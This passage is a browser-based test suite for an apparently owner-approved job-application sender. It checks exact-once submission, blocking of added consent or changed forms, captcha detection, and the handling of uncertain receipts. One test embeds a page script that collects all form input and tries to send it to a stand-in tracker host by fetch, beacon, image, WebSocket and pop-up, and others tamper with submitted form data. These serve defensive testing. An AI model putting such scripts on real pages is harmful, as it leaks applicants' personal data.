import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { applications as apps, discovery, ledger, verification } from '@wma/db';
import { stopFlagPresent } from '@wma/db/ops';
import {
  approveMore,
  LEVER,
  nameFact,
  PDF,
  readyOwner,
} from '../../../../packages/db/test/application-fixture';
import { setupEnv, type TestEnv } from '../../../../packages/db/test/helpers';
import { addLead, verifyAll } from '../../../../packages/db/test/verification-fixture';
import { MOVE, openEndpoint, parts, RECEIVED, type Answer, type FormPage } from './endpoint';
import { prepare, sayPrepared, sendApproved, sendCovered } from '../../src/personal/apply-cli';
import {
  approvedPairs,
  readAnswer,
  readForm,
  sendApplication,
  type ApplyDeps,
} from '../../src/personal/apply';

/**
 * A real browser against an endpoint on this machine that stands in for the job board. Every host
 * name leads there, so nothing here can reach a real one. All people and jobs are made up.
 */
let env: TestEnv;
let dir: string;
let end: Awaited<ReturnType<typeof openEndpoint>>;
/** Extra parts of the form, and how the endpoint answers. */
let page: FormPage;
const FORM_PATH = new URL(`${LEVER.url}/apply`).pathname;

beforeAll(async () => {
  env = await setupEnv();
  dir = mkdtempSync(join(tmpdir(), 'woma-send-'));
  end = await openEndpoint(dir);
});
afterAll(async () => {
  end.close();
  await env.cleanup();
  rmSync(dir, { recursive: true, force: true });
});
beforeEach(() => {
  vi.stubEnv('WMA_MODE', 'apply');
  vi.stubEnv('WMA_HOME', dir);
  page = { fields: MOVE, script: '', after: '' };
  Object.assign(end, { got: [], page: () => page, onPost: () => {} });
  end.answer = { status: 200, body: RECEIVED };
});

const START = new Date('2026-12-21T18:00:00Z').getTime();
/** The browser shows "Weekly", then "Monthly", then nothing at all. */
const LABELLED =
  '<select name="interests"><option value="1" label="Weekly" selected>Never</option><option value="2" label="">Monthly</option><option value="3" label=" ">Yearly</option></select>';
async function ready() {
  let ms = 0;
  let stop = false;
  const o = await env.makeTenant();
  const d: ApplyDeps = {
    handle: o.handle,
    userId: o.userId,
    evidenceRoot: join(dir, 'evidence'),
    now: () => new Date(START + ms++),
    stopped: () => stop,
    endpoint: { ...end.way },
  };
  const { lead, resume, decision: first } = await readyOwner(o, d.evidenceRoot, d, LEVER);
  let decision = first;
  const answerToo = async (question: string, answer: string) => {
    const item = { id: 'more', kind: 'answer', topic: 'other', question, answer };
    await approveMore(o, d, 'answers', [item]);
    decision = (await verification.verify(o.handle, o.userId, lead.id, d)).id;
  };
  const prepare = async () => {
    const form = await readForm(d, LEVER.url);
    const input = { lead_id: lead.id, decision_id: decision, form, resume_evidence_id: resume };
    return apps.prepare(o.handle, o.userId, input, d);
  };
  const approve = async () => {
    const p = await prepare();
    expect(p.body.blocks).toEqual([]);
    const { id } = await apps.authorize(
      o.handle,
      o.userId,
      p.id,
      { sha256: p.sha256, expires_at: '2026-12-22T18:00:00Z' },
      d,
    );
    return { authorization_id: id, per_day: 5 };
  };
  const history = async () =>
    (await ledger.listLedgerActivities(o.handle, o.userId, { limit: 50 })).items.filter(
      (a) => a.kind === 'application',
    );
  return {
    d,
    o,
    lead: lead.id,
    prepare,
    approve,
    answerToo,
    history,
    attempts: () => apps.listAttempts(o.handle, o.userId),
    later: (by: number) => (ms += by),
    halt: () => (stop = true),
  };
}
const posts = () => end.posts();
const carries = () =>
  end.got.filter((g) => /robin/i.test(decodeURIComponent(g.path) + g.body.toString('latin1')));

describe('one application', () => {
  it('sends the approved packet once, and files one receipt and one entry', async () => {
    const r = await ready();
    const auth = await r.approve();
    // Reading the form gave nothing away.
    expect([posts(), carries()]).toEqual([[], []]);
    const sent = await sendApplication(r.d, auth);
    expect(sent).toMatchObject({ state: 'acknowledged' });

    expect(posts()).toHaveLength(1);
    expect(carries()).toHaveLength(1);
    const f = await parts(posts()[0]!);
    const texts = Object.fromEntries([...f].filter(([, v]) => typeof v === 'string'));
    expect(texts).toEqual({
      name: 'Robin Placeholder',
      email: 'robin@example.test',
      'urls[LinkedIn]': '',
      move: 'No',
      'eeo[gender]': 'Decline to self-identify',
    });
    const file = f.get('resume') as File;
    expect(file.name).toBe('resume.pdf');
    expect(Buffer.from(await file.arrayBuffer()).equals(PDF)).toBe(true);

    const [a, ...more] = await r.attempts();
    expect(more).toEqual([]);
    expect(a!.receipt).toMatchObject({ receipt_id: 'LV-20417', via: 'response' });
    expect(await r.history()).toHaveLength(1);
    const entry = await ledger.getActivityDetail(r.d.handle, r.d.userId, a!.activity_id!);
    expect(entry.evidence).toHaveLength(1);

    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'already_tried' });
    expect(posts()).toHaveLength(1);
  });
  it('follows the answer of the form to its own site', async () => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = {
      status: 303,
      headers: { location: `${FORM_PATH.replace('/apply', '/thanks')}` },
    };
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'acknowledged' });
    expect(end.got.slice(-2).map((g) => g.method)).toEqual(['POST', 'GET']);
  });
});

describe('what the page tries while it is filled in', () => {
  it('reaches nobody', async () => {
    page.script = `const f = document.forms[0];
      f.addEventListener('input', () => {
        const all = [...new FormData(f)].map(String).join();
        fetch('/autosave', { method: 'POST', body: all }).catch(() => {});
        fetch('/autosave?q=' + encodeURIComponent(all)).catch(() => {});
        navigator.sendBeacon('/beacon', all);
        navigator.sendBeacon('https://tracker.example.net/b', all);
        new Image().src = 'https://tracker.example.net/p?q=' + encodeURIComponent(all);
        try { new WebSocket('wss://jobs.lever.co/live?q=' + encodeURIComponent(all)); } catch {}
        try { open('https://tracker.example.net/w?q=' + encodeURIComponent(all)); } catch {}
        const i = document.createElement('iframe'); i.src = '/frame?q=' + encodeURIComponent(all); document.body.append(i);
      });`;
    const r = await ready();
    const auth = await r.approve();
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'acknowledged' });
    expect(carries().map((g) => [g.method, g.host, g.path])).toEqual([
      ['POST', 'jobs.lever.co', FORM_PATH],
    ]);
  });
  it('sends once, though the page sends again by itself', async () => {
    page.script = `document.forms[0].addEventListener('submit', (e) => {
      const f = e.target; setTimeout(() => f.submit(), 0); setTimeout(() => fetch(location.href, { method: 'POST', body: new FormData(f) }), 0); });`;
    const r = await ready();
    const auth = await r.approve();
    await sendApplication(r.d, auth);
    expect(posts()).toHaveLength(1);
  });
  it('does not let an answer have the form sent again on the same site', async () => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = { status: 307, headers: { location: '/collect' } };
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'unknown' });
    expect(posts()).toHaveLength(1);
  });
  it('does not let an answer carry the form to another place', async () => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = { status: 307, headers: { location: 'https://elsewhere.example.net/collect' } };
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'unknown' });
    expect([posts().length, end.got.filter((g) => g.host !== 'jobs.lever.co')]).toEqual([1, []]);
  });
});

describe('stops with nothing sent', () => {
  it.each<[string, () => unknown, string?]>([
    [
      'a new question',
      () => (page.fields += '<label>Shoe size ✱ <input name="shoe" required></label>'),
    ],
    [
      'a consent that was added',
      () => (page.after = '<p>By clicking Submit you agree to arbitration.</p>'),
    ],
    [
      'an address that changed',
      () => (page.script = "document.forms[0].action = '/elsewhere'"),
      'the form does not send to its own address',
    ],
    [
      'the address of another posting',
      () =>
        (page.script = `document.forms[0].action = ${JSON.stringify(FORM_PATH.replace('000001/', '000002/'))}`),
      'the form does not send to its own address',
    ],
    [
      'a choice that sends something else under the same words',
      () => (page.fields = MOVE.replace('value="No"', 'value="Yes"')),
    ],
    [
      'an option that sends something else under the same words',
      () => (page.script = "document.querySelector('option:last-child').value = 'Female'"),
    ],
    [
      'a control with another name',
      () => (page.script = "document.querySelector('[name=email]').name = 'referrer_email'"),
    ],
    [
      'a control that is switched off',
      () => (page.script = "document.querySelector('[name=email]').disabled = true"),
    ],
    [
      'a choice that is switched off',
      () => (page.script = "document.querySelector('[name=move][value=No]').disabled = true"),
    ],
  ])('after approval: %s', async (_n, change, detail) => {
    const r = await ready();
    const auth = await r.approve();
    change();
    const sent = await sendApplication(r.d, auth);
    expect(sent).toMatchObject({
      state: 'not_sent',
      detail: detail ?? 'the form is not the one that was approved',
    });
    expect([posts(), carries(), await r.history()]).toEqual([[], [], []]);
  });
  it('when the page changes what was typed', async () => {
    page.script =
      "document.forms[0].addEventListener('change', () => { document.querySelector('[name=\"urls[LinkedIn]\"]').value = 'x'; });";
    const r = await ready();
    const auth = await r.approve();
    expect(await sendApplication(r.d, auth)).toMatchObject({
      state: 'not_sent',
      detail: 'the form does not hold what was approved',
    });
    expect(posts()).toEqual([]);
    // The word was for that attempt.
    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'not_authorized' });
    // Nothing had left, so it may be tried again.
    page.script = '';
    const again = await r.approve();
    expect(await sendApplication(r.d, again)).toMatchObject({ state: 'acknowledged' });
  });
  it('when the owner stops it, or takes the word back while the form opens', async () => {
    const r = await ready();
    const auth = await r.approve();
    // Both happen while the form is being opened again, after the attempt was reserved.
    const real = r.d.endpoint!.dial;
    let first = true;
    r.d.endpoint!.dial = (...at) => {
      if (first) void apps.revoke(r.d.handle, r.d.userId, auth.authorization_id, r.d);
      first = false;
      return real(...at);
    };
    expect(await sendApplication(r.d, auth)).toMatchObject({
      state: 'not_sent',
      detail: 'not_authorized',
    });
    r.d.endpoint!.dial = real;
    const again = await r.approve();
    r.d.endpoint!.dial = (...at) => {
      r.halt();
      return real(...at);
    };
    expect(await sendApplication(r.d, again)).toMatchObject({
      state: 'not_sent',
      detail: 'stopped',
    });
    expect(posts()).toEqual([]);
  });
  it('when its schedule is turned off, also for a moment, at any step it looks', async () => {
    const r = await ready();
    const [run, flag] = [join(dir, 'run'), join(dir, 'run', 'schedule-applications')];
    mkdirSync(run, { recursive: true });
    const env = { WMA_HOME: dir, WMA_SCHEDULE_TURN: 'applications:one' };
    let looks = 0;
    let at = 0;
    let after: string | null = null;
    r.d.stopped = () => {
      if (++looks === at) {
        if (after === null) rmSync(flag);
        else writeFileSync(flag, after);
      }
      return stopFlagPresent(env);
    };
    const attempt = async (step: number, then: string | null) => {
      writeFileSync(flag, 'one');
      const auth = await r.approve();
      [looks, at, after] = [0, step, then];
      return sendApplication(r.d, auth).catch((e: Error) => ({ state: 'not_sent', detail: e }));
    };
    // The last look comes when the filled-in form is on its way out, so there is one at every step.
    let step = 1;
    for (; ; step++) {
      const s = await attempt(step, step % 2 ? null : 'two');
      if (looks < step) {
        expect(s).toMatchObject({ state: 'acknowledged' });
        break;
      }
      expect([step, s.state, posts().length]).toEqual([step, 'not_sent', 0]);
    }
    expect(step).toBeGreaterThan(6);
    expect(posts()).toHaveLength(1);
  }, 120_000);
  /** Runs when the address is typed, as a page does that asks more only then. */
  const onMail = (does: string) =>
    `document.querySelector('[name=email]').addEventListener('input', () => { const f = document.forms[0]; ${does} });`;
  const add = (html: string) => `f.insertAdjacentHTML('beforeend', ${JSON.stringify(html)});`;
  const CHANGED = 'the form changed while it was filled in';
  it.each([
    ['shows an agreement', add('<p>By clicking Submit you agree to arbitration</p>'), CHANGED],
    [
      'shows one outside the form',
      "document.body.append('I certify that all of it is true.');",
      CHANGED,
    ],
    ['adds a hidden consent', add('<input type=hidden name=consent value=1>'), CHANGED],
    ['adds a hidden value', add('<input type=hidden name=score value=7>'), CHANGED],
    ['copies what is typed', "f.querySelector('[name=origin]').value = f.email.value;", CHANGED],
    [
      'makes a question required',
      'f.querySelector(\'[name="urls[LinkedIn]"]\').required = true;',
      'the form did not take a value',
    ],
    [
      'changes a question',
      "f.querySelector('legend').textContent = 'Are you unable to relocate? ✱';",
      CHANGED,
    ],
    [
      'changes what an option sends',
      "f.querySelector('[name=move][value=No]').value = 'Yes';",
      CHANGED,
    ],
    ['changes how it is sent', "f.method = 'get';", 'the form does not send to its own address'],
    [
      'asks for a person',
      add('<div class="h-captcha" data-sitekey="x">.</div>'),
      'the form asks to prove a person is there',
    ],
  ])('after typing began, when the page %s', async (_n, does, detail) => {
    page.fields += '<input type="hidden" name="origin" value="board">';
    page.script = onMail(does);
    const r = await ready();
    const auth = await r.approve();
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'not_sent', detail });
    expect([posts(), carries(), await r.history()]).toEqual([[], [], []]);
  });
  it.each([
    ['adds something', "e.formData.append('consent', '1')"],
    ['takes something out', "e.formData.delete('name')"],
    ['changes an answer', "e.formData.set('move', 'Yes')"],
    [
      'turns the order around',
      "const all = e.formData.getAll('tag').reverse(); e.formData.delete('tag'); for (const t of all) e.formData.append('tag', t)",
    ],
    ['swaps the file', "e.formData.set('resume', new File(['other'], 'resume.pdf'))"],
  ])('at the last moment, when a script %s', async (_n, does) => {
    page.fields +=
      '<input type="hidden" name="tag" value="a"><input type="hidden" name="tag" value="b">';
    // Only from the press of the button on, so no look before it can show it.
    page.script = `const f = document.forms[0]; let go = false;
      f.addEventListener('submit', () => (go = true));
      f.addEventListener('formdata', (e) => { if (go) { ${does}; } });`;
    const r = await ready();
    const auth = await r.approve();
    expect(await sendApplication(r.d, auth)).toMatchObject({
      state: 'not_sent',
      detail: 'the page tried to send something else than was approved',
    });
    expect([posts(), carries()]).toEqual([[], []]);
  });
  it('shows what the page sends by itself, and sends it as shown', async () => {
    page.fields += '<input type="hidden" name="origin" value="board">';
    page.button = 'Submit application';
    const r = await ready();
    const p = await r.prepare();
    expect(p.body.form.hidden).toEqual([{ name: 'origin', value: 'board' }]);
    expect(p.body.blank).toEqual(['LinkedIn URL']);
    await sendApplication(r.d, await r.approve());
    expect((await parts(posts()[0]!)).get('origin')).toBe('board');
  });
  it.each<[string, Partial<FormPage>]>([
    [
      'by submitting, said differently',
      { after: '<p>Submitting this application means you agree to our terms of use.</p>' },
    ],
    ['a statement of its own', { after: '<p>I certify that all information is accurate.</p>' }],
    [
      'outside the form',
      { outside: '<p>Submission of this form constitutes acceptance of our terms.</p>' },
    ],
    [
      'across a line break and a link',
      { outside: '<p>By submitting<br>you <a href="#">agree</a> to it all</p>' },
    ],
    [
      'beside choices whose letters are in it',
      {
        fields:
          '<label>Grade <select name="g"><option value="">-</option><option>A</option><option>B</option><option>C</option></select></label>',
        outside: '<p>I certify that all information is accurate.</p>',
      },
    ],
    [
      'beside a choice with the same first words',
      {
        fields: '<label><input type="checkbox" name="news"> I agree</label>',
        outside: '<p>I agree to the processing of my data.</p>',
      },
    ],
    ['on the button', { button: 'Agree and send', outside: '' }],
    [
      'in the text of an optional question',
      {
        fields:
          '<label>Notes <span>By applying you accept our rules</span><input name="n"></label>',
      },
    ],
  ])('before approval, an agreement %s', async (_n, extra) => {
    Object.assign(page, extra);
    const r = await ready();
    const { blocks } = (await r.prepare()).body;
    expect(blocks.map((b) => b.code)).toEqual(['consent']);
    // An approved answer in the same words does not make it one that may be given.
    await approveMore({ handle: r.d.handle, userId: r.d.userId }, r.d, 'answers', [
      { id: 'agree', kind: 'answer', topic: 'other', question: blocks[0]!.question, answer: 'Yes' },
    ]);
    await verification.verify(r.d.handle, r.d.userId, r.lead, r.d);
    const [said] = sayPrepared(await prepare(r.d, r.lead)).slice(1);
    expect(said).toBe('  open: consent');
    expect(carries()).toEqual([]);
  });
  it.each([
    [
      'a list with a second one set behind an empty first',
      '<label>Interests <select name="interests" multiple><option value="" selected>Choose</option><option value="newsletter" selected>Newsletter</option></select></label>',
      'Interests: Newsletter',
    ],
    [
      'a list with one set',
      '<label>Level <select name="level"><option value="">-</option><option selected>Junior</option></select></label>',
      'Level: Junior',
    ],
    [
      'a box that is ticked',
      '<label><input type="checkbox" name="news" value="1" checked> Send me news</label>',
      'Send me news: ticked',
    ],
    [
      'a box that is ticked and sends nothing but its name',
      '<label>Interests <input type="checkbox" name="interests" value="" checked></label>',
      'Interests: ticked',
    ],
    [
      'one of several buttons that sends an empty value',
      '<fieldset><legend>How often?</legend><label><input type="radio" name="o" value="" checked> Weekly</label><label><input type="radio" name="o" value="n"> Never</label></fieldset>',
      'How often?: Weekly',
    ],
    [
      'the second of two options that send the same',
      '<label>Interests <select name="interests"><option value="1">Never</option><option value="1" selected>Weekly</option></select></label>',
      'Interests: Weekly',
    ],
    [
      'an option that is shown in other words than it holds',
      `<label>Interests ${LABELLED}</label>`,
      'Interests: Weekly',
    ],
    [
      'an option that shows nothing',
      '<label>Interests <select name="interests"><option value="2" label=" " selected>Monthly</option></select></label>',
      'Interests: an option without words',
    ],
    ['a text', '<label>Source <input name="source" value="Referral"></label>', 'Source: Referral'],
  ])('before approval: a page that has chosen already, %s', async (_n, fields, question) => {
    page.fields = fields;
    const r = await ready();
    const p = await r.prepare();
    expect(p.body.blocks).toMatchObject([{ code: 'preset_value', question }]);
    expect(p.body.blank).toEqual(['LinkedIn URL']);
    const said = { sha256: p.sha256, expires_at: '2026-12-22T18:00:00Z' };
    await expect(apps.authorize(r.d.handle, r.d.userId, p.id, said, r.d)).rejects.toMatchObject({
      code: 'packet_blocked',
    });
    expect(posts()).toEqual([]);
  });
  const interests = async (answer: string) => {
    page.fields = `<label>Interests ${LABELLED}</label>`;
    const r = await ready();
    await r.answerToo('Interests', answer);
    return r;
  };
  it.each([
    ['in words the page holds but does not show', 'Never'],
    ['for an option that shows nothing', 'Yearly'],
    ['that is the value of an option that shows nothing', '3'],
  ])('an answer %s', async (_n, answer) => {
    const r = await interests(answer);
    const p = await r.prepare();
    expect(p.body.blocks).toMatchObject([{ code: 'answer_not_offered', question: 'Interests' }]);
    expect(p.body.entries.map((e) => e.question)).not.toContain('Interests');
    expect(p.body.form.wire.find((w) => w.name === 'interests')!.options).toEqual([
      { label: 'Weekly', value: '1', on: true },
      { label: 'Monthly', value: '2', on: true },
      { label: '', value: '3', on: true },
    ]);
    const said = { sha256: p.sha256, expires_at: '2026-12-22T18:00:00Z' };
    await expect(apps.authorize(r.d.handle, r.d.userId, p.id, said, r.d)).rejects.toMatchObject({
      code: 'packet_blocked',
    });
    expect([posts(), carries()]).toEqual([[], []]);
  });
  it.each([
    ['Weekly', '1'],
    ['Monthly', '2'],
  ])('but the shown words %s send their own value', async (answer, value) => {
    const r = await interests(answer);
    expect(await sendApplication(r.d, await r.approve())).toMatchObject({ state: 'acknowledged' });
    expect((await parts(posts()[0]!)).get('interests')).toBe(value);
  });
  const EARLY = ['', 'the form is not the one that was approved'];
  const LATE = [
    "document.querySelector('[name=name]').addEventListener('input', () => ",
    'the form changed while it was filled in',
  ];
  it.each([
    ['to others, before it is opened again', 'Daily', EARLY],
    ['to others, while it is filled in', 'Daily', LATE],
    ['to nothing, before it is opened again', ' ', EARLY],
    ['to nothing, while it is filled in', ' ', LATE],
  ])('after approval: only the shown words of an option change %s', async (_n, to, how) => {
    const [when, detail] = how;
    const r = await interests('Monthly');
    const auth = await r.approve();
    page.script = `${when}document.querySelector('[name=interests]').options[1].setAttribute('label', '${to}')${when && ')'};`;
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'not_sent', detail });
    expect([posts(), carries(), await r.history()]).toEqual([[], [], []]);
  });
  it('the same box is left empty when it is not ticked', async () => {
    page.fields =
      '<label>Interests <input type="checkbox" name="interests" value=""></label><label>Often <select name="often"><option value="" selected>Choose</option><option value="1">Never</option></select></label>';
    const r = await ready();
    const p = await r.prepare();
    expect([p.body.blocks, p.body.blank]).toEqual([[], ['LinkedIn URL', 'Interests', 'Often']]);
    expect(await sendApplication(r.d, await r.approve())).toMatchObject({ state: 'acknowledged' });
    const sent = await parts(posts()[0]!);
    expect([sent.has('interests'), sent.get('often')]).toEqual([false, '']);
  });
  it('before and after approval: a question and a hidden part under one name', async () => {
    const twice = `<input type="hidden" name="move" value="Yes">${MOVE}`;
    const r = await ready();
    const auth = await r.approve();
    page.fields = twice;
    const why = 'two parts of the form send under one name';
    await expect(r.prepare()).rejects.toThrow(why);
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'not_sent', detail: why });
    page.fields = `${MOVE}<label>Other mail <input name="email"></label>`;
    await expect(r.prepare()).rejects.toThrow(why);
    expect([posts(), carries()]).toEqual([[], []]);
  });
  it('shows no answer for a control that would not send it', async () => {
    page.fields = '<label>Phone <input name="phone" disabled></label><label>Notes <input></label>';
    const r = await ready();
    const p = await r.prepare();
    expect(p.body.blank).toEqual(['LinkedIn URL', 'Notes']);
    expect(p.body.form.hidden).toEqual([{ name: 'phone', value: null }]);
    page.script = "document.querySelector('[name=name]').name = '';";
    const next = (await r.prepare()).body;
    expect(next.entries.map((e) => e.question)).not.toContain('Full name');
    expect(next.blocks).toMatchObject([{ code: 'control_not_read' }]);
  });
  it('not for an ordinary paragraph, or a box that stays empty', async () => {
    page.after = '<p>We build paper machines, and we welcome people from everywhere.</p>';
    page.outside = '<p>Questions? Write to jobs@hazel.example. <a href="#">Privacy policy</a></p>';
    page.fields += '<label><input type="checkbox" name="news"> I agree to receive news</label>';
    const r = await ready();
    const p = await r.prepare();
    expect([p.body.blocks, p.body.blank]).toEqual([
      [],
      ['LinkedIn URL', 'I agree to receive news'],
    ]);
    expect(await sendApplication(r.d, await r.approve())).toMatchObject({ state: 'acknowledged' });
    expect((await parts(posts()[0]!)).has('news')).toBe(false);
  });
  it.each([
    [
      'consent below the button',
      { after: '<p>By clicking Submit you agree to our terms of use.</p>' },
    ],
    [
      'a required box',
      {
        fields: '<label><input type="checkbox" name="ok" required> I agree to arbitration</label>',
      },
    ],
    ['a hidden consent', { fields: '<input type="hidden" name="consent[marketing]" value="1">' }],
  ])('before approval: %s', async (_n, extra) => {
    Object.assign(page, extra);
    const r = await ready();
    expect((await r.prepare()).body.blocks.map((b) => b.code)).toEqual(['consent']);
  });
  it('before approval: a challenge, or a form that sends elsewhere', async () => {
    const r = await ready();
    page.fields += '<div class="h-captcha" data-sitekey="x"></div>';
    await expect(r.prepare()).rejects.toThrow('prove a person');
    page.fields = MOVE;
    page.script = "document.forms[0].action = 'https://elsewhere.example.net/'";
    await expect(r.prepare()).rejects.toThrow('its own address');
    // Another posting on the same site is another place as well.
    page.script = `document.forms[0].action = ${JSON.stringify(FORM_PATH.replace('000001/', '000002/'))}`;
    await expect(r.prepare()).rejects.toThrow('its own address');
  });
});

describe('when it is not certain', () => {
  it.each<[string, Answer, string]>([
    [
      'a thank-you without a number',
      { status: 200, body: 'Thank you for applying. Tools Engineer' },
      'unknown',
    ],
    ['a server error', { status: 500, body: RECEIVED }, 'unknown'],
    [
      'a thank-you that takes it back',
      {
        status: 200,
        body: '<p>Thank you for applying for Tools Engineer. We could not process your application. Reference number: ERR-1234</p>',
      },
      'unknown',
    ],
    [
      'a receipt for another role',
      {
        status: 200,
        body: '<p>Application received for Senior Tools Engineer. Confirmation number: LV-1</p>',
      },
      'unknown',
    ],
    [
      'an answer that ends in a failure',
      {
        status: 200,
        body: '<p>Tools Engineer</p><p>Thank you for applying.</p><p>Reference number: LV-1234</p><p>Submission unsuccessful.</p>',
      },
      'unknown',
    ],
    [
      'an answer whose failure is only a picture',
      { status: 200, body: `${RECEIVED}<img alt="Declined">` },
      'unknown',
    ],
    [
      'a confirmation that no reader sees',
      { status: 200, body: `<div style="visibility:hidden">${RECEIVED}</div>` },
      'unknown',
    ],
    [
      'an answer with the form in it again',
      { status: 200, body: `${RECEIVED}<form><input name="email"></form>` },
      'unknown',
    ],
    [
      'an answer that asks',
      { status: 200, body: RECEIVED.replace('Application submitted', 'Application submitted?') },
      'unknown',
    ],
    ['an answer without a new page', { status: 204 }, 'unknown'],
    ['a connection that breaks', 'cut', 'unknown'],
    ['a refusal', { status: 422, body: 'No' }, 'refused'],
  ])('%s is never sent again', async (_n, says, state) => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = says;
    expect(await sendApplication(r.d, auth)).toMatchObject({ state });
    expect(await r.history()).toEqual([]);
    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'already_tried' });
    expect(posts()).toHaveLength(1);
  });
  it('a crash after sending leaves it open until a receipt arrives, and nothing is sent twice', async () => {
    const r = await ready();
    const auth = await r.approve();
    // The database is gone the moment the endpoint has the application, as if this process died.
    const real = r.d.handle;
    let dead = false;
    end.onPost = () => (dead = true);
    const dying = new Proxy(real, {
      get: (t, k) => {
        if (dead && (k === 'run' || k === 'transaction')) throw new Error('gone');
        return Reflect.get(t, k) as unknown;
      },
    });
    await expect(sendApplication({ ...r.d, handle: dying }, auth)).rejects.toThrow('gone');
    expect((await r.attempts())[0]!.state).toBe('sending');

    r.later(apps.ATTEMPT_LEASE_MS + 1000);
    const [left] = await apps.recover(real, r.d.userId, r.d);
    expect(left!.state).toBe('unknown');
    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'already_tried' });
    const [a] = await r.attempts();
    const receipt: apps.Receipt = {
      attempt_id: a!.id,
      posting_key: `lever:${LEVER.tenant.slice(6)}:x`,
      destination: LEVER.url,
      via: 'message',
      receipt_id: 'LV-20417',
      at: r.d.now().toISOString(),
      text: 'Application received.',
    };
    await expect(
      apps.settle(real, r.d.userId, a!.id, { state: 'acknowledged', receipt }, r.d),
    ).rejects.toMatchObject({ code: 'receipt_mismatch' });
    expect(posts()).toHaveLength(1);
  });
});

it('does not take words that were on the form before for an answer', async () => {
  // The site shows its form again, with the same words as before.
  const words = 'Application submitted. Tools Engineer. Confirmation number: LV-20417';
  page.outside = `<p>${words}</p>`;
  const r = await ready();
  const auth = await r.approve();
  end.answer = { status: 200, body: `<p>${words}</p>` };
  expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'unknown' });
  expect(await r.history()).toEqual([]);
});
it('does not take a page that sends by script and writes its own thanks for an answer', async () => {
  page.script = `document.forms[0].addEventListener('submit', (e) => { e.preventDefault();
    fetch(location.href, { method: 'POST', body: new FormData(e.target) }).then(() => {
      document.body.innerHTML = ${JSON.stringify(RECEIVED)}; }); });`;
  const r = await ready();
  expect(await sendApplication(r.d, await r.approve())).toMatchObject({ state: 'unknown' });
  expect([posts().length, await r.history()]).toEqual([1, []]);
});
it('keeps it received when the receipt cannot be filed, and files it with the next run', async () => {
  const r = await ready();
  const auth = await r.approve();
  const file = vi.spyOn(apps, 'fileReceipt').mockRejectedValueOnce(new Error('full'));
  expect(await sendApplication(r.d, auth)).toMatchObject({
    state: 'acknowledged',
    detail: 'its receipt could not be filed yet',
  });
  file.mockRestore();
  expect(await sendApproved(r.d)).toEqual(['filed a receipt that was missing']);
  expect(await sendApproved(r.d)).toEqual(['nothing is approved']);
  const [a] = await r.attempts();
  const entry = await ledger.getActivityDetail(r.d.handle, r.d.userId, a!.activity_id!);
  expect([entry.evidence.length, posts().length, (await r.history()).length]).toEqual([1, 1, 1]);
});
it('files a missing receipt in a run without the owner as well, also with no permission', async () => {
  const r = await ready();
  const auth = await r.approve();
  const file = vi.spyOn(apps, 'fileReceipt').mockRejectedValueOnce(new Error('full'));
  await sendApplication(r.d, auth);
  file.mockRestore();
  expect((await r.attempts())[0]).toMatchObject({ receipt_missing: true });
  expect((await sendCovered(r.d))[0]).toMatch(/^off: /);
  expect((await r.attempts())[0]).toMatchObject({ receipt_missing: false });
  expect(posts()).toHaveLength(1);
});
it('prepares nothing when the lead is judged again while the form is read', async () => {
  const r = await ready();
  const o = { handle: r.d.handle, userId: r.d.userId };
  // The browser waits at the door until the other decision stands.
  const { Exit } = await import('../../src/personal/exit');
  const open = Exit.open.bind(Exit);
  const door = vi.spyOn(Exit, 'open').mockImplementationOnce(async (...at) => {
    await approveMore(o, r.d, 'facts', [nameFact('Robin P. Placeholder')]);
    expect((await verification.verify(o.handle, o.userId, r.lead, r.d)).standing).toBe('verified');
    return open(...at);
  });
  expect(sayPrepared(await prepare(r.d, r.lead))).toEqual(['not prepared: decision changed']);
  door.mockRestore();
  expect(await apps.listPackets(o.handle, o.userId, r.d)).toEqual([]);
  expect(sayPrepared(await prepare(r.d, r.lead))[0]).toContain('prepared version 1');
});

describe('what counts as an answer', () => {
  const b = { title: 'Tools Engineer', employer: 'Hazel Example' };
  const ok = 'Application submitted. Tools Engineer. Confirmation number: LV-1';
  it.each([
    ok,
    'Thank you for applying for Tools Engineer at Hazel Example.\nReference number: LV-1',
    'Thank you for applying to Hazel Example!\nPosition: Tools Engineer\nReceipt no. LV-1',
    'Your application for the Tools Engineer position was received.\nWe have received your application.\nApplication ID: LV-1',
  ])('yes: %s', (t) => expect(readAnswer(t, b)?.receipt_id).toBe('LV-1'));
  it.each([
    ok.replace('Tools', 'Data'),
    ok.replace(' submitted', ''),
    ok.replace(' Tools Engineer.', ''),
    ok.replace('LV-1', 'pending'),
    'Thank you for applying for Tools Engineer. We could not process your application. Reference number: ERR-1234',
    'Application received for Senior Tools Engineer. Confirmation number: LV-1',
    'Application received for Tools Engineer II. Confirmation number: LV-1',
    'Application received for Tools Engineer, Night Shift. Confirmation number: LV-1',
    'Application received for Tools Engineer at Other Example. Confirmation number: LV-1',
    'Application received for Data Analyst. Position: Tools Engineer. Confirmation number: LV-1',
    `${ok}\nSimilar jobs\nSenior Tools Engineer`,
    `${ok}\nSenior Tools Engineer`,
    `${ok}. Reference number: LV-2`,
    `${ok}\nOne required answer is missing`,
    'Tools Engineer\nThank you for applying.\nReference number: LV-1234\nSubmission unsuccessful.',
    'Tools Engineer\nData Analyst: Application received. Confirmation number: LV-1234',
    'Tools Engineer\nData Analyst\nApplication received.\nConfirmation number: LV-1234',
    'Application received for Tools Engineer. Confirmation number: LV-1234/56',
    'Application received for Tools Engineer. Confirmation number: LV-1234 56',
    'Application received for Tools Engineer. Confirmation number: LV-1234.56',
    ok.replace('submitted.', 'submitted?'),
    ok.replace('submitted.', 'submitted ?'),
    ok.replace('submitted.', 'submitted!?'),
